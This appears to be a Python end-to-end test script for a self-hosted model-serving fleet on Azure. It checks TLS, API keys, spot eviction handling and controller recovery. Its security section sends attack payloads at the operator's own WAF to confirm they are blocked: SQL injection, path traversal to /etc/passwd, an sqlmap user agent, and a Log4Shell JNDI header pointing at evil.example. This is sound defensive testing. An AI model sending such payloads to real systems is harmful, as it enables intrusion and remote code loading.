#!/usr/bin/env python3
"""End-to-end validation of a deployed Fleet environment (issue #17).

    scripts/azure-e2e.py deploy/environments/<env>.local.json

Checks, in order:
 1. capacity: every model reaches its replica target;
 2. HTTPS API through the public endpoint (trusted certificate, streaming,
    non-streaming, models list) with a freshly created key;
 3. edge security: WAF blocks attacks, allows code-heavy prompts; validation;
    internal ports closed; actuators refuse non-gateway callers;
 4. eviction: `az vm simulate-eviction` under continuous traffic — the node
    drains, a replacement in another region becomes ready, no request fails;
 5. controller outage: with the controller stopped an evicted node is
    restarted by its actuator's timer from the last desired state;
 6. controller restart adopts the fleet (new epoch).
"""
from __future__ import annotations

import importlib.util
import json
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

spec = importlib.util.spec_from_file_location("deploy", Path(__file__).with_name("deploy.py"))
deploy = importlib.util.module_from_spec(spec)
sys.modules["deploy"] = deploy  # dataclasses resolve their module by name
spec.loader.exec_module(deploy)

RESULTS: list[tuple[str, bool, str]] = []


def check(name: str, ok: bool, detail: str = "") -> bool:
    RESULTS.append((name, ok, detail))
    print(f"  [{'PASS' if ok else 'FAIL'}] {name}{' — ' + detail if detail else ''}", flush=True)
    return ok


def request(method: str, url: str, *, body=None, headers=None, timeout=60, raw: bytes | None = None):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    hdrs = {"Content-Type": "application/json", "User-Agent": "fleet-e2e/1.0", **(headers or {})}
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode(errors="replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers)
    except Exception as e:  # noqa: BLE001
        return 0, str(e), {}


class Fleet:
    def __init__(self, env_path: str):
        self.env = deploy.Env(env_path)
        self.base = f"https://{self.env.state['gateway_fqdn']}"
        self.key = ""

    def status(self) -> dict:
        try:
            return json.loads(deploy.ssh(self.env, "curl -fsS http://127.0.0.1:9102/v1/status", check=False) or "{}")
        except json.JSONDecodeError:
            return {}

    def ready(self) -> set[str]:
        return {n["id"] for n in self.status().get("nodes", []) if n["status"] == "ready"}

    def wait(self, what: str, predicate, timeout: float, interval: float = 3) -> float | None:
        start = time.time()
        while time.time() - start < timeout:
            try:
                if predicate():
                    return time.time() - start
            except Exception:  # noqa: BLE001
                pass
            time.sleep(interval)
        print(f"  timed out after {timeout:.0f}s waiting for {what}")
        return None

    def chat(self, stream=False, content="Say hello", extra=None, headers=None):
        body = {"model": "mock-small", "messages": [{"role": "user", "content": content}], "stream": stream,
                "max_tokens": 16, **(extra or {})}
        return request("POST", f"{self.base}/v1/chat/completions", body=body,
                       headers={"Authorization": f"Bearer {self.key}", **(headers or {})})

    def node(self, node_id: str) -> deploy.Node:
        return next(n for n in self.env.nodes() if n.id == node_id)

    def simulate_eviction(self, node_id: str) -> None:
        n = self.node(node_id)
        deploy.az("vm", "simulate-eviction", "-g", n.resource_group, "-n", n.vm_name,
                  subscription=n.subscription, output="none")


def capacity(f: Fleet) -> None:
    print("1. capacity")
    targets = {m["name"]: m["replicas"] for m in f.env.cfg["models"]}
    t = f.wait("replica targets", lambda: all(
        v["ready"] >= targets[k] for k, v in f.status().get("models", {}).items()) and f.status().get("models"), 1200, 10)
    check("models reach replica target", t is not None, f"{t:.0f}s, ready nodes {sorted(f.ready())}" if t else "")


def api(f: Fleet) -> None:
    print("2. public API")
    out = deploy.ssh(f.env, "sudo -u fleet /usr/local/bin/fleet-gateway keys --file /var/lib/fleet/gateway/keys.json "
                            "create --name e2e --rpm 3000 --tpm 10000000 --max-concurrency 64")
    f.key = next(line.split()[1] for line in out.splitlines() if line.startswith("secret:"))
    # The gateway picks up key file changes within half a second.
    f.wait("new key active", lambda: request("GET", f"{f.base}/v1/models", headers={"Authorization": f"Bearer {f.key}"})[0] == 200, 30, 0.5)
    t = f.wait("trusted TLS certificate", lambda: request("GET", f"{f.base}/healthz")[0] == 200, 300, 5)
    check("HTTPS with publicly trusted certificate", t is not None)
    ctx = ssl.create_default_context()
    with socket.create_connection((f.env.state["gateway_fqdn"], 443), timeout=10) as sock:
        with ctx.wrap_socket(sock, server_hostname=f.env.state["gateway_fqdn"]) as tls:
            check("TLS version", tls.version() in ("TLSv1.3", "TLSv1.2"), f"{tls.version()}, issuer {dict(x[0] for x in tls.getpeercert()['issuer']).get('organizationName')}")
    import subprocess
    h2 = subprocess.run(["curl", "-s", "-o", "/dev/null", "-w", "%{http_code} %{http_version}", "--http2",
                         "-H", f"Authorization: Bearer {f.key}", f"{f.base}/v1/models"], capture_output=True, text=True).stdout
    check("HTTP/2 clients (curl, browsers) pass the WAF", h2 == "200 2", h2)
    code, body, headers = request("GET", f"{f.base}/v1/models", headers={"Authorization": f"Bearer {f.key}"})
    check("GET /v1/models", code == 200 and "mock-small" in body, body[:120])
    lower = {k.lower(): v for k, v in headers.items()}
    check("security headers", "max-age" in lower.get("strict-transport-security", "")
          and lower.get("x-content-type-options") == "nosniff")
    code, body, _ = f.chat()
    check("non-streaming completion", code == 200 and '"usage"' in body, body[:120])
    code, body, _ = f.chat(stream=True)
    check("streaming completion", code == 200 and body.rstrip().endswith("data: [DONE]") and '"usage":{' not in body,
          f"{body.count('data:')} events")
    code, _, _ = request("POST", f"{f.base}/v1/chat/completions", body={"model": "mock-small", "messages": []},
                         headers={"Authorization": "Bearer sk-fleet-wrong"})
    check("invalid key rejected", code == 401)


def security(f: Fleet) -> None:
    print("3. edge security")
    code, _, _ = f.chat(content="Review: SELECT * FROM users WHERE id='1' OR 1=1; <script>alert(1)</script>; cat /etc/passwd")
    check("code-heavy prompt allowed by WAF", code == 200, str(code))
    auth = {"Authorization": f"Bearer {f.key}"}
    attacks = {
        "SQL injection in query": request("GET", f"{f.base}/v1/models?id=1%27%20OR%20%271%27=%271", headers=auth),
        "path traversal": request("GET", f"{f.base}/v1/models/..%2f..%2fetc%2fpasswd", headers=auth),
        "scanner user agent": request("GET", f"{f.base}/v1/models", headers={**auth, "User-Agent": "sqlmap/1.7"}),
        "Log4Shell header": f.chat(headers={"X-Api-Version": "${jndi:ldap://evil.example/a}"}),
    }
    for name, (code, body, _) in attacks.items():
        check(f"WAF blocks {name}", code == 403, f"{code} {body[:80]}")
    code, _, _ = request("POST", f"{f.base}/v1/chat/completions", raw=b"x", headers={**auth, "Content-Type": "text/plain"})
    check("non-JSON body rejected", code in (403, 415), str(code))
    code, body, _ = f.chat(extra={"max_tokens": 10_000_000})
    check("cost bounds enforced", code == 400, body[:80])
    ip = f.env.state["gateway_ip"]
    for port in (80, 7001, 9101, 9102):
        s = socket.socket()
        s.settimeout(3)
        closed = s.connect_ex((ip, port)) != 0
        s.close()
        check(f"gateway port {port} closed from the internet", closed)
    for name, actuator in f.env.state["actuators"].items():
        key = (f.env.secrets / f"actuator-{name}.key").read_text().strip()
        code, _, _ = request("GET", f"{actuator['url']}/v1/states", headers={"x-functions-key": key})
        check(f"actuator {name} refuses non-gateway caller", code == 403, str(code))
    for node in f.env.nodes():
        try:
            nic = deploy.az("network", "nic", "show", "-g", node.resource_group, "-n", f"fleet-{node.id}-nic",
                            subscription=node.subscription)
        except SystemExit as e:
            print(f"  [SKIP] node {node.id} has no public IP — Azure CLI cannot read this tenant ({str(e).splitlines()[1][:60]}...)")
            continue
        has_pip = any(c.get("publicIPAddress") for c in nic["ipConfigurations"])
        check(f"node {node.id} has no public IP", not has_pip)


class Traffic:
    def __init__(self, f: Fleet, workers: int = 4):
        self.f, self.stop, self.results = f, threading.Event(), []
        self.threads = [threading.Thread(target=self.loop, daemon=True) for _ in range(workers)]

    def loop(self):
        while not self.stop.is_set():
            code, body, _ = self.f.chat(stream=True)
            node = body.split('"content":"', 1)[1].split("-t0", 1)[0] if code == 200 and '-t0' in body else "?"
            self.results.append((time.time(), code, node))

    def __enter__(self):
        for t in self.threads:
            t.start()
        return self

    def __exit__(self, *exc):
        self.stop.set()
        for t in self.threads:
            t.join(timeout=90)


def eviction(f: Fleet) -> str | None:
    print("4. Spot eviction under load")
    before = f.ready()
    victim = sorted(before)[0]
    # Azure triggers a simulated eviction within 30 minutes; the Preempt
    # notice precedes deallocation by at least 30 seconds.
    with Traffic(f, workers=2) as traffic:
        time.sleep(10)
        started = time.time()
        f.simulate_eviction(victim)
        t_drain = f.wait(f"{victim} draining", lambda: any(
            n["id"] == victim and n["status"] == "draining" for n in f.status()["nodes"]), 1800, 2)
        check(f"{victim} drained after eviction notice", t_drain is not None,
              f"{time.time() - started:.0f}s after simulate-eviction" if t_drain else "")
        t_ready = f.wait("replacement ready", lambda: len(f.ready() - {victim}) >= 2, 900, 5)
        replacement = sorted(f.ready() - before)
        check("replacement ready in another region", t_ready is not None and bool(replacement),
              f"{replacement} after {time.time() - started:.0f}s" if t_ready else "")
        time.sleep(10)
    failures = [r for r in traffic.results if r[1] != 200]
    check("no client request failed during eviction", not failures,
          f"{len(traffic.results)} requests, {len(failures)} failed {failures[:3]}")
    status = f.status()
    check("evicted region in backoff", any(k.startswith("region:") for k in status.get("backoff_remaining_secs", {})),
          json.dumps(status.get("backoff_remaining_secs")))
    return replacement[0] if replacement else None


def controller_outage(f: Fleet, node_id: str | None) -> None:
    print("5. controller outage")
    if not node_id:
        check("controller outage test", False, "no replacement node to evict")
        return
    n = f.node(node_id)

    def settled():
        view = deploy.az("vm", "get-instance-view", "-g", n.resource_group, "-n", n.vm_name,
                         "--query", "instanceView.statuses[].code", subscription=n.subscription)
        return "ProvisioningState/succeeded" in view and "PowerState/running" in view

    # Azure ignores a simulated eviction issued while a start is still in progress.
    f.wait(f"{node_id} fully started", settled, 600, 10)
    time.sleep(60)
    deploy.ssh(f.env, "sudo systemctl stop fleet-controller")
    actuator = f.env.state["actuators"][n.tenant]
    started = time.time()
    f.simulate_eviction(node_id)

    def power():
        vms = deploy.az("vm", "list", "-g", n.resource_group, "-d", "--query", f"[?name=='{n.vm_name}'].powerState",
                        subscription=n.subscription)
        return vms[0] if vms else ""

    went_down = f.wait(f"{node_id} evicted", lambda: power() == "VM deallocated", 1800, 10)
    back = f.wait(f"{node_id} restarted by actuator timer", lambda: power() == "VM running", 900, 15)
    check("actuator timer restores evicted node without controller", went_down is not None and back is not None,
          f"running again {time.time() - started:.0f}s after eviction ({actuator['app']})" if back else "")
    deploy.ssh(f.env, "sudo systemctl start fleet-controller")
    t = f.wait("controller adoption", lambda: f.status().get("epoch", 0) > 0 and all(
        v["ready"] >= v["target"] for v in f.status()["models"].values()), 600, 5)
    check("restarted controller adopts the fleet", t is not None,
          f"epoch {f.status().get('epoch')}, ready {sorted(f.ready())}" if t else "")


def main() -> int:
    f = Fleet(sys.argv[1])
    if len(sys.argv) > 3 and sys.argv[2] == "--outage-only":
        controller_outage(f, sys.argv[3])
        failed = [r for r in RESULTS if not r[1]]
        return 1 if failed else 0
    capacity(f)
    api(f)
    security(f)
    replacement = eviction(f)
    controller_outage(f, replacement)
    failed = [r for r in RESULTS if not r[1]]
    print(f"\n{len(RESULTS) - len(failed)}/{len(RESULTS)} checks passed")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
